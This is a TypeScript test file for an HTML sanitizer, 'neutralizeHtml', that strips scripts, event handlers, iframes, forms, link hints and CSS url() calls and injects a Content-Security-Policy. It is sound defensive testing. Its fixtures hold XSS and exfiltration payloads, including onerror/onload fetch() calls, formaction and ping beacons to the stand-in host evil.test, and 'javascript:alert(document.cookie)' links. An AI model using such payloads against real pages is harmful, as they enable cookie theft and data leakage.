/**
 * DOM rewriter of the rendered-response view (`safeHtmlDom.ts`).
 *
 * Every expected value comes from the policy contract in `safeHtml.ts`
 * (imported, never copied by hand): the tag set, the event attributes, the
 * link rel sets and the exact CSP. The rewriter parses with `DOMParser`, which
 * Node lacks, so this file gives it happy-dom's window's DOMParser before
 * calling `neutralizeHtml`. Nothing else of happy-dom is used: the assertions
 * are plain `assert.match` on the serialized HTML string.
 */

import { test } from "node:test";
import assert from "node:assert/strict";
import { Window } from "happy-dom";

// `safeHtmlDom.ts` does `new DOMParser()` with no injectable parameter. Assign
// the DOM implementation once, before any `neutralizeHtml` call.
(globalThis as { DOMParser?: unknown }).DOMParser = new Window().DOMParser;

import {
  DROPPED_TAGS,
  EVENT_ATTRS,
  LINK_HINT_RELS,
  LINK_RESOURCE_RELS,
  cspFor,
} from "../src/components/shared/safeHtml.ts";
import { neutralizeHtml } from "../src/components/shared/safeHtmlDom.ts";

test("neutralizeHtml drops every DROPPED_TAG and keeps safe text", () => {
  const dropped = Array.from(DROPPED_TAGS)
    .map((tag) => `<${tag} data-how="${tag}">${tag} payload</${tag}>`)
    .join("");
  const body = `<!DOCTYPE html><html><head></head><body>${dropped}<p>safe paragraph</p></body></html>`;
  const { html } = neutralizeHtml(body, "text/html", "blocked", null);
  for (const tag of DROPPED_TAGS) {
    assert.doesNotMatch(html, new RegExp(`<${tag}\\b`, "i"), `tag ${tag} must be removed`);
  }
  assert.match(html, /<p>safe paragraph<\/p>/);
});

test("neutralizeHtml strips every EVENT_ATTRS attribute and keeps safe text", () => {
  const attrs = Array.from(EVENT_ATTRS)
    .map((name) => ` ${name}="x-${name}"`)
    .join("");
  const body = `<!DOCTYPE html><html><head></head><body><div${attrs}>safe div</div></body></html>`;
  const { html } = neutralizeHtml(body, "text/html", "blocked", null);
  for (const name of EVENT_ATTRS) {
    assert.doesNotMatch(html, new RegExp(`\\b${name}=`, "i"), `attribute ${name} must be removed`);
  }
  assert.match(html, /<div>safe div<\/div>/);
});

test("neutralizeHtml removes formaction, ping and srcdoc but keeps the element and its text", () => {
  const body =
    '<!DOCTYPE html><html><head></head><body>' +
    '<button formaction="https://evil.test/exfil" ping="https://evil.test/beacon" srcdoc="<p>x</p>">click</button>' +
    "</body></html>";
  const { html } = neutralizeHtml(body, "text/html", "blocked", null);
  assert.match(html, /<button>click<\/button>/);
  assert.doesNotMatch(html, /formaction/i);
  assert.doesNotMatch(html, /ping=/i);
  assert.doesNotMatch(html, /srcdoc/i);
});

test("neutralizeHtml turns an anchor into a span without href, dangerous or ordinary alike", () => {
  const dangerous =
    '<!DOCTYPE html><html><head></head><body><a href="javascript:alert(document.cookie)">click me</a></body></html>';
  const dangerousOut = neutralizeHtml(dangerous, "text/html", "blocked", null).html;
  assert.match(dangerousOut, /<span>click me<\/span>/);
  assert.doesNotMatch(dangerousOut, /<a\b/i);
  assert.doesNotMatch(dangerousOut, /href=/i);
  assert.doesNotMatch(dangerousOut, /javascript:/i);

  const ordinary =
    '<!DOCTYPE html><html><head></head><body><a href="https://real-site.test/page">click me</a></body></html>';
  const ordinaryOut = neutralizeHtml(ordinary, "text/html", "blocked", null).html;
  assert.match(ordinaryOut, /<span>click me<\/span>/);
  assert.doesNotMatch(ordinaryOut, /<a\b/i);
  assert.doesNotMatch(ordinaryOut, /href=/i);
  assert.doesNotMatch(ordinaryOut, /real-site\.test/);
});

test("neutralizeHtml neutralizes CSS url() and @import under blocked", () => {
  const body =
    "<!DOCTYPE html><html><head><style>" +
    '@import url("https://evil.test/track.css");' +
    "body { background-image: url(https://evil.test/exfil.png); }" +
    "</style></head><body>" +
    "<p style=\"background-image:url('https://evil.test/style-exfil.png')\">styled</p>" +
    "</body></html>";
  const { html } = neutralizeHtml(body, "text/html", "blocked", null);
  // Both the <style> block (keeps the space after the colon) and the inline
  // style attribute (the whole value became `none`) are rewritten.
  assert.match(html, /<style>body \{ background-image: none; \}<\/style>/);
  assert.match(html, /<p style="background-image:none">styled<\/p>/);
  assert.doesNotMatch(html, /evil\.test/i);
  assert.doesNotMatch(html, /@import/i);
  assert.doesNotMatch(html, /url\(/i);
});

test("neutralizeHtml resolves relative CSS URLs against the base and drops non-http schemes under external", () => {
  const body =
    "<!DOCTYPE html><html><head><style>" +
    "body { background-image: url(../img/x.png); }" +
    "</style></head><body>" +
    "<p style=\"background-image:url(ftp://x)\">styled</p>" +
    "</body></html>";
  const { html } = neutralizeHtml(body, "text/html", "external", "https://safe.test/page");
  assert.match(html, /url\("https:\/\/safe\.test\/img\/x\.png"\)/);
  assert.match(html, /background-image:\s*none/);
});

test("neutralizeHtml removes link hint rels under any policy", () => {
  for (const policy of ["blocked", "external"] as const) {
    const links = Array.from(LINK_HINT_RELS)
      .map((rel) => `<link rel="${rel}" href="https://evil.test/hint-${rel}">`)
      .join("");
    const body = `<!DOCTYPE html><html><head>${links}</head><body><p>ok</p></body></html>`;
    const { html } = neutralizeHtml(body, "text/html", policy, "https://safe.test/page");
    assert.doesNotMatch(html, /evil\.test/i, `hints must be gone under ${policy}`);
    for (const rel of LINK_HINT_RELS) {
      assert.doesNotMatch(html, new RegExp(`rel="${rel}"`, "i"), `${rel} must be gone under ${policy}`);
    }
  }
});

test("neutralizeHtml keeps only resource link rels, and only under external", () => {
  assert.ok(LINK_RESOURCE_RELS.has("stylesheet"));
  const stylesheet = '<link rel="stylesheet" href="https://cdn.example-shop.test/app.css">';

  const blocked = neutralizeHtml(
    `<!DOCTYPE html><html><head>${stylesheet}</head><body><p>ok</p></body></html>`,
    "text/html",
    "blocked",
    "https://safe.test/page",
  ).html;
  assert.doesNotMatch(blocked, /<link\b/i);
  assert.doesNotMatch(blocked, /cdn\.example-shop\.test/i);

  const external = neutralizeHtml(
    `<!DOCTYPE html><html><head>${stylesheet}</head><body><p>ok</p></body></html>`,
    "text/html",
    "external",
    "https://safe.test/page",
  ).html;
  assert.match(external, /<link rel="stylesheet" href="https:\/\/cdn\.example-shop\.test\/app\.css">/);
});

test("neutralizeHtml resolves a relative icon href against the base under external", () => {
  const body =
    '<!DOCTYPE html><html><head><link rel="icon" href="/favicon.ico"></head><body><p>ok</p></body></html>';
  const { html } = neutralizeHtml(body, "text/html", "external", "https://safe.test/page");
  assert.match(html, /<link rel="icon" href="https:\/\/safe\.test\/favicon\.ico">/);
});

test("neutralizeHtml removes meta refresh and the target's own CSP meta", () => {
  const body =
    '<!DOCTYPE html><html><head>' +
    '<meta http-equiv="refresh" content="0;url=https://evil.test">' +
    '<meta http-equiv="Content-Security-Policy" content="default-src *">' +
    "</head><body><p>ok</p></body></html>";
  const { html } = neutralizeHtml(body, "text/html", "blocked", null);
  assert.doesNotMatch(html, /refresh/i);
  assert.doesNotMatch(html, /evil\.test/i);
  assert.doesNotMatch(html, /default-src \*/);
});

test("neutralizeHtml injects the policy CSP as the first child of head", () => {
  const body =
    '<!DOCTYPE html><html><head><title>example-shop.test page</title><meta charset="utf-8"></head>' +
    "<body><p>ok</p></body></html>";
  const { html } = neutralizeHtml(body, "text/html", "blocked", null);
  const headMatch = /<head>([\s\S]*?)<\/head>/i.exec(html);
  assert.ok(headMatch, "rendered document must have a head");
  const first = /^<meta http-equiv="Content-Security-Policy" content="([^"]*)">/.exec(headMatch[1]!);
  assert.ok(first, "first child of head must be the CSP meta");
  assert.equal(first![1], cspFor("blocked"));
  // No other CSP meta may survive.
  assert.equal((html.match(/Content-Security-Policy/g) ?? []).length, 1);
});

test("neutralizeHtml passes a non-HTML body through untouched", () => {
  const body = "plain text body";
  const result = neutralizeHtml(body, "application/json", "blocked", null);
  assert.deepEqual(result, { html: "plain text body", truncated: false, originalLength: body.length });
});

test("neutralizeHtml kitchen sink under external resolves a legitimate relative image and kills every active vector", () => {
  const body =
    "<!DOCTYPE html><html><head><title>example-shop.test</title>" +
    '<link rel="preconnect" href="https://evil.test">' +
    "<style>body { background-image: url(https://evil.test/exfil.png); }</style>" +
    "</head><body>" +
    '<script>alert("x")</script>' +
    '<img src="img/ok.png" onerror="fetch(\'https://evil.test/onerror\')">' +
    '<img src="https://evil.test/net.png" onload="fetch(\'https://evil.test/onload\')">' +
    '<iframe src="https://evil.test/frame"></iframe>' +
    '<form action="https://evil.test/post"><input name="a"></form>' +
    '<a href="javascript:alert(1)">link</a>' +
    "<p>safe text here</p>" +
    "</body></html>";
  const { html } = neutralizeHtml(body, "text/html", "external", "https://safe.test/shop/page");
  assert.match(html, /<p>safe text here<\/p>/);
  assert.match(html, /<img src="https:\/\/safe\.test\/shop\/img\/ok\.png">/);
  assert.doesNotMatch(html, /<script\b/i);
  assert.doesNotMatch(html, /onerror\s*=/i);
  assert.doesNotMatch(html, /onload\s*=/i);
  assert.doesNotMatch(html, /javascript:/i);
  assert.doesNotMatch(html, /<iframe\b/i);
  assert.doesNotMatch(html, /<form\b/i);
  assert.doesNotMatch(html, /preconnect/i);
});
